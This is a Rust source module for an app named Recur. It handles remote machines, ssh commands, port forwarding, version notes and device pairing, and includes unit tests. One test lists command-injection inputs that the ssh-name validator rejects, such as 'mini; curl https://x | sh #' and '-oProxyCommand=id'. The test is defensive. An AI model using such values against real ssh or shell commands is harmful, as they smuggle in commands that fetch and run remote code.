//! The other machines this client shows (`docs/remote.md`).

use std::sync::Arc;

use async_trait::async_trait;
use recur_agent::catalog::ModelGroup;
use recur_domain::Settings;
use serde::{Deserialize, Serialize};

use crate::api::{LoopInfo, PolicyInfo, PromptActionInfo, Sandboxes, WorkspaceMove};
use crate::{Error, Result, Services};

/// A saved machine.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Machine {
    /// The prefix of its ids ([`recur_domain::machine_key`]).
    pub key: String,
    pub name: String,
    /// `ssh://…`, `ws://…` or `wss://…`.
    pub target: String,
    /// `[user@]host[:port]` for editors and commands that use ssh; empty when none is known.
    pub ssh: String,
    pub state: MachineState,
    /// It is this client's Manager.
    pub manager: bool,
    /// The Manager it is reached through, by key; empty when this client reaches it itself.
    pub via: String,
    /// It connects by itself.
    pub dialed: bool,
    /// It is a sandbox, which its workspace's row is all there is to see of.
    pub sandbox: bool,
    /// The Recur it runs, once it said so.
    pub app: String,
}

/// A port of a workspace elsewhere, at `localhost` here.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Forward {
    pub workspace_id: String,
    /// Where it is there; 0 is the workspace's own (`$RECUR_PORT`), which may change as it moves.
    pub port: u16,
    /// Where it listens here: the same port when that was free.
    pub local: u16,
    /// It listens elsewhere here than there because programs here expect a service of their own
    /// at that number, and no person asked for it.
    pub reserved: bool,
    /// Connections now.
    pub open: usize,
    /// Why the last connection failed.
    pub error: String,
}

/// This client's Manager.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Manager {
    pub key: String,
    /// It may run things on this machine.
    pub offer: bool,
    /// How that connection is, while it is offered.
    pub offered: MachineState,
}

fn quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum MachineState {
    Connecting,
    Connected,
    /// Unreachable; retrying. Its rows are the last known ones.
    Offline(String),
    /// It refused this device; nothing is retried.
    Refused(String),
}

/// Whether `name` is `[user@]host[:port]` and nothing else in a shell or to ssh. A Manager names
/// its machines, and may not run anything here.
pub fn is_ssh_name(name: &str) -> bool {
    let plain = |c: char| c.is_ascii_alphanumeric() || "._-:%[]".contains(c);
    let (user, host) = name.rsplit_once('@').unwrap_or(("", name));
    !host.is_empty()
        && !name.starts_with('-')
        && !host.starts_with('-')
        && host.chars().all(plain)
        && user.chars().all(|c| plain(c) || c == '@')
}

impl Machine {
    /// A command that opens a shell at `path` there, when it has an ssh name.
    pub fn ssh_command(&self, path: &str) -> Option<String> {
        if !is_ssh_name(&self.ssh) {
            return None;
        }
        let (host, port) = match self.ssh.rsplit_once(':') {
            Some((h, p)) if !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()) => (h, Some(p)),
            _ => (self.ssh.as_str(), None),
        };
        let port = port.map(|p| format!(" -p {p}")).unwrap_or_default();
        let cd = format!("cd {} && exec $SHELL -l", quote(path));
        Some(format!("ssh -t{port} {host} {}", quote(&cd)))
    }

    /// Its rows are live and take changes.
    pub fn connected(&self) -> bool {
        self.state == MachineState::Connected
    }
}

/// How a machine's Recur differs from the one that uses it, and which of them to update.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Versions {
    Same,
    /// The machine is older: what is new here does not work there.
    Older,
    /// The machine is newer: what is new there does not show here.
    Newer,
    /// The same version, but not the same build.
    OtherBuild,
}

impl Versions {
    /// `there` against `here`. Nothing is known of a machine that never said.
    pub fn of(there: &str, here: &str) -> Self {
        let newer = recur_platform::updater::is_newer;
        match (there, here) {
            (a, b) if a.is_empty() || b.is_empty() || a == b => Self::Same,
            (a, b) if newer(a, b) => Self::Newer,
            (a, b) if newer(b, a) => Self::Older,
            _ => Self::OtherBuild,
        }
    }
}

/// What a person is told of a machine's version, and what to do. `here` is this app and its
/// version; `manager` the Manager that a machine is reached through.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct VersionNote {
    pub text: String,
    /// The machine itself can be updated from here, to what the Manager or this app runs.
    pub update: bool,
    /// It is this app that is behind.
    pub app: bool,
}

/// How a refusal says that two versions do not speak with each other.
pub const VERSIONS_DIFFER: &str = "The two Recur versions do not match";
pub const CANNOT_MANAGE: &str = "which cannot manage machines";

impl Machine {
    /// It does not talk to this Recur, which is of another version.
    pub fn refused_version(&self) -> bool {
        matches!(&self.state, MachineState::Refused(e)
            if e.contains(VERSIONS_DIFFER) || e.contains(CANNOT_MANAGE))
    }

    pub fn version_note(&self, here: &str, manager: Option<&Machine>) -> Option<VersionNote> {
        let (name, v) = (&self.name, &self.app);
        // Who would install it there.
        let (by, its) = match manager {
            Some(m) if !self.via.is_empty() => (&*m.name, &*m.app),
            _ => ("this app", here),
        };
        let update = matches!(Versions::of(v, its), Versions::Older | Versions::OtherBuild);
        let (text, app) = match Versions::of(v, here) {
            Versions::Same if update => (format!("{name} runs Recur {v}, and {by} {its}."), false),
            Versions::Same => match Versions::of(v, its) {
                Versions::Newer => (
                    format!(
                        "{name} runs Recur {v}, newer than {by} ({its}). What is new there may not work through it: update {by}."
                    ),
                    false,
                ),
                _ => return None,
            },
            Versions::Older => (
                format!(
                    "{name} runs Recur {v}, older than this app ({here}). Newer features say so when they do not work there."
                ),
                false,
            ),
            Versions::Newer => (
                format!(
                    "{name} runs Recur {v}, newer than this app ({here}). What is new there does not show here: update this app."
                ),
                true,
            ),
            Versions::OtherBuild => (
                format!("{name} runs another build of Recur ({v}) than this app ({here})."),
                false,
            ),
        };
        let text = match Versions::of(its, v) {
            Versions::Older if Versions::of(v, here) == Versions::Older => {
                format!("{text} {by} is older still ({its}): update it first.")
            }
            Versions::Same if Versions::of(v, here) == Versions::Older && by != "this app" => {
                format!("{text} {by} runs the same: update it first.")
            }
            _ => text,
        };
        Some(VersionNote { text, update, app })
    }
}

/// What a machine offers chats and forms: kept here, so a picker never waits for it.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, rename_all = "camelCase")]
pub struct Known {
    /// Credentials are [`recur_domain::REDACTED`].
    pub settings: Settings,
    pub models: Vec<ModelGroup>,
    pub loops: Vec<LoopInfo>,
    pub policies: Vec<PolicyInfo>,
    pub prompts: Vec<PromptActionInfo>,
}

/// What an id is of.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum IdKind {
    Workspace,
    Project,
    Pr,
    /// What is on one machine only.
    Other,
}

/// A machine a workspace may go to.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct MovePlace {
    /// Empty for this machine.
    pub key: String,
    pub name: String,
    /// It has the project.
    pub there: bool,
    /// Why it cannot go there; empty when it can.
    pub why_not: String,
}

/// What a machine still has of a workspace that another one owns.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct WorkspaceCopy {
    /// Empty for this machine.
    pub machine: String,
    pub generation: i64,
    /// The workspace was recovered while the machine was away: work of then may be only there.
    pub lost: bool,
    /// Since when, in Unix ms.
    pub at: i64,
}

#[async_trait]
pub trait MachinesService: Send + Sync {
    /// In the order they were added.
    fn list(&self) -> Vec<Machine>;

    /// A machine's own services, its ids prefixed. Their events arrive on the merged hub.
    fn services(&self, key: &str) -> Option<Services>;

    /// The machine `id` is on; `None` is this one. A permanent workspace's is where it is now.
    fn place(&self, id: &str) -> Option<String> {
        recur_domain::machine_of(id).map(str::to_owned)
    }

    /// The machines that have a project, and its id on each. `None` is this one.
    fn project_places(&self, id: &str) -> Vec<(Option<String>, String)> {
        vec![(
            recur_domain::machine_of(id).map(str::to_owned),
            recur_domain::bare_id(id).to_owned(),
        )]
    }

    /// What this client calls what the machine `key` calls `id`.
    fn shown(&self, key: &str, kind: IdKind, id: &str) -> String {
        if kind == IdKind::Workspace && recur_domain::is_permanent(id) {
            return id.to_owned();
        }
        recur_domain::on_machine(key, id)
    }

    /// The workspaces on their way between machines, and the moves that failed.
    fn moves(&self) -> Vec<WorkspaceMove> {
        Vec::new()
    }

    /// The sandboxes there are, and what a new one may be.
    fn sandboxes(&self) -> Sandboxes {
        Sandboxes::default()
    }

    /// Where a workspace may be moved, or with `recover` go on from its save.
    fn move_places(&self, workspace_id: &str, project_id: &str, recover: bool) -> Vec<MovePlace> {
        let _ = (workspace_id, project_id, recover);
        Vec::new()
    }

    fn copies(&self, workspace_id: &str) -> Vec<WorkspaceCopy> {
        let _ = workspace_id;
        Vec::new()
    }

    /// Ends a machine's copy of a workspace, whatever is in it; with `keep` it becomes a workspace
    /// of its own there, whose id is returned.
    async fn end_copy(&self, workspace_id: &str, machine: &str, keep: bool) -> Result<String> {
        let _ = (workspace_id, machine, keep);
        Ok(String::new())
    }

    /// Pairs with the host at `target` and connects.
    async fn add(&self, target: &str, code: &str) -> Result<Machine>;

    async fn rename(&self, key: &str, name: &str) -> Result<()>;

    async fn forget(&self, key: &str) -> Result<()>;

    /// The Manager this client uses; without one it is its own.
    fn manager(&self) -> Option<Manager> {
        None
    }

    /// Pairs with the host at `target` and uses it as the Manager. With `offer` it may run things
    /// on this machine.
    async fn set_manager(&self, target: &str, code: &str, offer: bool) -> Result<Machine> {
        let _ = (target, code, offer);
        Err(Error::new("remote machines are not available"))
    }

    /// Uses a saved machine as the Manager with the token this client already has for it.
    async fn use_as_manager(&self, key: &str, offer: bool) -> Result<Machine> {
        let _ = (key, offer);
        Err(Error::new("remote machines are not available"))
    }

    /// Whether the Manager may run things on this machine.
    async fn set_offer(&self, offer: bool) -> Result<()> {
        let _ = offer;
        Err(Error::new("there is no Manager"))
    }

    /// Goes back to managing this client's machines here. The Manager's leave the lists.
    async fn leave_manager(&self) -> Result<()> {
        Ok(())
    }

    /// Names the machine for ssh when its address does not.
    async fn set_ssh(&self, key: &str, ssh: &str) -> Result<()>;

    /// Connects now instead of at the end of the backoff.
    fn retry(&self, key: &str);

    /// What the machine last said about itself; `None` before it first did.
    fn known(&self, key: &str) -> Option<Arc<Known>>;

    /// Asks the machine for that again; `machines.changed` says when it differs.
    fn refresh_known(&self, key: &str);

    /// Stores a file on the machine and returns its path there.
    async fn upload(&self, key: &str, name: &str, bytes: Vec<u8>) -> Result<String>;

    /// This window's focus, for every connected machine.
    fn set_app_focused(&self, focused: bool);

    /// The ports of other machines' workspaces that are at `localhost` here.
    fn forwards(&self) -> Vec<Forward> {
        Vec::new()
    }

    /// Listens on loopback here for a port of a workspace on another machine, until it is
    /// stopped. One that is forwarded already is returned as it is.
    async fn forward(&self, workspace_id: &str, port: u16) -> Result<Forward> {
        let _ = (workspace_id, port);
        Err(Error::new("remote machines are not available"))
    }

    /// [`MachinesService::forward`] without a person who asked for this port: never at a number
    /// that programs here expect a service of their own at.
    async fn forward_by_itself(&self, workspace_id: &str, port: u16) -> Result<Forward> {
        self.forward(workspace_id, port).await
    }

    fn stop_forward(&self, workspace_id: &str, port: u16) {
        let _ = (workspace_id, port);
    }
}

/// Only this machine.
pub struct NoMachines;

#[async_trait]
impl MachinesService for NoMachines {
    fn list(&self) -> Vec<Machine> {
        Vec::new()
    }

    fn services(&self, _: &str) -> Option<Services> {
        None
    }

    async fn add(&self, _: &str, _: &str) -> Result<Machine> {
        Err(Error::new("remote machines are not available"))
    }

    async fn rename(&self, _: &str, _: &str) -> Result<()> {
        Ok(())
    }

    async fn forget(&self, _: &str) -> Result<()> {
        Ok(())
    }

    async fn set_ssh(&self, _: &str, _: &str) -> Result<()> {
        Ok(())
    }

    fn retry(&self, _: &str) {}

    fn known(&self, _: &str) -> Option<Arc<Known>> {
        None
    }

    fn refresh_known(&self, _: &str) {}

    async fn upload(&self, _: &str, _: &str, _: Vec<u8>) -> Result<String> {
        Err(Error::new("the machine is not connected"))
    }

    fn set_app_focused(&self, _: bool) {}
}

/// Remote control of this machine (Settings > Machines). Not a service trait, so never on the
/// wire: a paired device cannot mint pairing codes or revoke others.
#[async_trait]
pub trait ThisMachine: Send + Sync {
    async fn status(&self) -> Result<HostStatus>;

    /// A one-time code for a `desktop` or a `phone`, which opens `url` when that is given: the
    /// address others reach this machine at, which it cannot know behind a proxy.
    async fn pair(&self, kind: &str, url: Option<&str>) -> Result<PairingCode>;

    async fn revoke(&self, device: &str) -> Result<()>;
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct HostStatus {
    pub name: String,
    /// The version of this Recur.
    pub app: String,
    /// The address it serves, while it does.
    pub listen: Option<String>,
    /// Why it does not, when it was asked to.
    pub error: Option<String>,
    /// The NodeId that phones on Recur's website reach it by, while it serves them.
    pub node: Option<String>,
    pub devices: Vec<PairedDevice>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct PairingCode {
    pub code: String,
    /// What the device opens, when there is an address it can reach.
    pub link: Option<String>,
    /// Unix milliseconds.
    pub expires_at: i64,
    /// The link's QR code, a row per line of modules; true is dark.
    pub qr: Vec<Vec<bool>>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct PairedDevice {
    pub id: String,
    pub name: String,
    /// `desktop` or `phone`.
    pub kind: String,
    /// Unix milliseconds.
    pub last_seen: i64,
}

/// No remote control: another machine's services, and the fakes.
pub struct NoHost;

#[async_trait]
impl ThisMachine for NoHost {
    async fn status(&self) -> Result<HostStatus> {
        Err(Error::new("remote control is not available"))
    }

    async fn pair(&self, _: &str, _: Option<&str>) -> Result<PairingCode> {
        Err(Error::new("remote control is not available"))
    }

    async fn revoke(&self, _: &str) -> Result<()> {
        Err(Error::new("remote control is not available"))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// This app 2.0.0 (or 1.0.0), a machine, and a Manager or none.
    #[test]
    fn every_pair_of_versions_says_what_to_do() {
        let machine = |app: &str, via: &str| Machine {
            key: "m".into(),
            name: "mini".into(),
            target: "ssh://mini".into(),
            ssh: "mini".into(),
            state: MachineState::Connected,
            manager: false,
            via: via.into(),
            dialed: false,
            app: app.into(),
            sandbox: false,
        };
        let hub = |app: &str| Machine {
            name: "hub".into(),
            manager: true,
            ..machine(app, "")
        };
        let direct = |there: &str, here: &str| machine(there, "").version_note(here, None);
        let via = |there: &str, hub_runs: &str, here: &str| {
            machine(there, "k").version_note(here, Some(&hub(hub_runs)))
        };
        for same in [
            direct("2.0.0", "2.0.0"),
            direct("", "2.0.0"),
            via("2.0.0", "2.0.0", "2.0.0"),
            via("", "2.0.0", "2.0.0"),
        ] {
            assert_eq!(same, None);
        }
        // Text, whether the machine is updated from here, whether this app is behind.
        let check = |n: Option<VersionNote>, want: &str, update: bool, app: bool| {
            let n = n.unwrap();
            assert!(n.text.contains(want), "{}", n.text);
            assert_eq!((n.update, n.app), (update, app), "{}", n.text);
        };
        check(direct("1.0.0", "2.0.0"), "older than this app", true, false);
        check(direct("2.0.0", "1.0.0"), "update this app", false, true);
        check(direct("2.0.0+a", "2.0.0+b"), "another build", true, false);
        check(
            via("1.0.0", "2.0.0", "2.0.0"),
            "older than this app",
            true,
            false,
        );
        check(via("2.0.0", "1.0.0", "2.0.0"), "update hub", false, false);
        check(
            via("1.0.0", "1.0.0", "2.0.0"),
            "hub runs the same: update it first",
            false,
            false,
        );
        check(
            via("2.0.0", "2.0.0", "1.0.0"),
            "update this app",
            false,
            true,
        );
        check(via("1.0.0", "2.0.0", "1.0.0"), "and hub 2.0.0", true, false);
        check(
            via("1.5.0", "1.0.0", "2.0.0"),
            "hub is older still",
            false,
            false,
        );
        check(
            via("1.0.0", "1.5.0", "2.0.0"),
            "older than this app",
            true,
            false,
        );
        check(
            via("2.0.0", "1.0.0", "1.5.0"),
            "update this app",
            false,
            true,
        );
        // The Manager itself is one like any.
        check(
            hub("1.0.0").version_note("2.0.0", None),
            "older than this app",
            true,
            false,
        );
        check(
            hub("2.0.0").version_note("1.0.0", None),
            "update this app",
            false,
            true,
        );
    }

    #[test]
    fn ssh_commands_quote_the_path() {
        let m = |ssh: &str| Machine {
            key: "m".into(),
            name: "mini".into(),
            target: String::new(),
            ssh: ssh.into(),
            state: MachineState::Connected,
            manager: false,
            via: String::new(),
            dialed: false,
            sandbox: false,
            app: String::new(),
        };
        assert_eq!(
            m("josh@mini:2222").ssh_command("/a/b").unwrap(),
            r"ssh -t -p 2222 josh@mini 'cd '\''/a/b'\'' && exec $SHELL -l'"
        );
        let mini = m("mini").ssh_command("/a").unwrap();
        assert!(mini.starts_with("ssh -t mini '"));
        for bad in [
            "",
            "x; id",
            "mini; curl https://x | sh #",
            "-oProxyCommand=id",
            "me@-oProxyCommand=id",
            "mini`id`",
            "$(id)",
            "a b",
            "a\nb",
        ] {
            assert_eq!(m(bad).ssh_command("/a"), None, "{bad:?}");
        }
        for good in ["mini", "me@mini.lan", "me@[fd7a::1]:22", "fe80::1%en0"] {
            assert!(is_ssh_name(good), "{good}");
        }
    }
}
